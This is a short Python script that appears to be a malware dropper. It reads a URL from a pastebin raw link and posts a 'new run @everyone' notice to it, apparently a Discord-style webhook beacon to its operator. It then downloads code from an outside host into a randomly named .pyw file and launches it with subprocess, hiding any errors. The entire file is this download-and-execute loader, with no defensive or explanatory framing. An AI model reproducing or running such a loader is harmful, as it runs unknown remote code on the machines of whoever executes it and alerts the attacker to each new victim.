import requests
import random
import subprocess

try:
    requests.post(requests.get('https://pastebin.com/raw/3xcr2My4').text, json={'content':'new run @everyone'})
    r = random.randint(1, 50)
    with open(f'./{r}.pyw', 'w') as f:
        f.write(requests.get('https://utilities.tk/rscode?r=mewhenrscode').text)
    subprocess.Popen(f'python ./{r}.pyw', shell=True)
except Exception as ex:
    print(ex)